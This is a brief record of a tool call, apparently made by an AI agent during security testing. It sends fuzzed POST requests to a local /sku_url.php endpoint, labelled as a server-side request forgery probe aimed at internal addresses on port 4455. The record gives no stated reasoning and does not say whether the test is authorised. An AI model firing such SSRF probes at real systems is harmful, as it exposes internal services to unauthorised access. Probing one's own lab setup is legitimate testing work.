# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":3,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}","variables":{"u":["http://127.0.0.1:4455/","http://127.0.0.1:4455/api","http://127.0.0.1:4455/model"]}},"identifier":"sku_url_ssrf_raw"}
```

